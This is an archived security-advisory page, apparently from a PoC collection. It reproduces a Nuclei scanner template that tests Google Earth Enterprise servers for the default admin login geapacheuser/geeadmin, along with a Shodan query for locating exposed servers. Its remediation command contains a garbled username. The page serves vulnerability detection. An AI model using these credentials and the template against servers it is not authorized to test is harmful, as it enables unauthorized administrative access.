---
title: 'google-earth-dlogin: Google Earth Enterprise Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Google Earth Enterprise
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/google/google-earth-dlogin.yaml
biupoc_url: https://poc.biu.life/ti/IaBhXGLkaG-ZqifpMpi0PJKgtIpzsj9Lxldi8HMdSvTKvGhP3oX6RaWs1Vqm89tPhmOPW6XOm7fMe9nnGWXeUy6Kzo5Gy1C-PAk
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/google/google-earth-dlogin.yaml
- https://s4e.io/tools/google-earth-enterprise-default-login-scanner
- https://johnjhacking.com/blog/gee-exploitation/
- https://www.opengee.org/geedocs/5.3.8/answer/geeServerAdmin/signInAdminConsole.html
- https://www.opengee.org/geedocs/5.2.2/answer/3230746.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/google/google-earth-dlogin.yaml
---

# google-earth-dlogin: Google Earth Enterprise Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IaBhXGLkaG-ZqifpMpi0PJKgtIpzsj9Lxldi8HMdSvTKvGhP3oX6RaWs1Vqm89tPhmOPW6XOm7fMe9nnGWXeUy6Kzo5Gy1C-PAk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Google Earth Enterprise
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Google Earth Enterprise default login credentials were discovered.

## PoC

```yaml
id: google-earth-dlogin

info:
  name: Google Earth Enterprise Default Login
  author: orpheus,johnjhacking
  severity: high
  description: |
    Google Earth Enterprise default login credentials were discovered.
  remediation: |
    To reset the username and password:

    sudo /opt/google/gehttpd/bin/htpasswd -c
    /opt/google/gehttpd/conf.d/.htpasswd geapacheuse"
  reference:
    - https://johnjhacking.com/blog/gee-exploitation/
    - https://www.opengee.org/geedocs/5.2.2/answer/3470759.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
    shodan-query: title:"GEE Server"
  tags: default-login,google-earth,vuln

http:
  - raw:
      - |
        GET /admin/ HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    attack: pitchfork
    payloads:
      username:
        - geapacheuser
      password:
        - geeadmin

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        condition: and
        words:
          - 'DashboardPanel'
          - 'Earth Enterprise Server'
# digest: 4a0a00473045022060ef2dc789eab7643fcafc1692381fc371c6b7711d4f193111f77505a91374eb022100f481ab00bf068c1f7e4d097767884bf6074837d13dbf790d6d7034504cb0c2f2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-earth-dlogin-google-earth-enterprise-default-login.yaml`](../../pocs/2025/2025_google-earth-dlogin-google-earth-enterprise-default-login.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/google/google-earth-dlogin.yaml
- https://s4e.io/tools/google-earth-enterprise-default-login-scanner
- https://johnjhacking.com/blog/gee-exploitation/
- https://www.opengee.org/geedocs/5.3.8/answer/geeServerAdmin/signInAdminConsole.html
- https://www.opengee.org/geedocs/5.2.2/answer/3230746.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/google/google-earth-dlogin.yaml
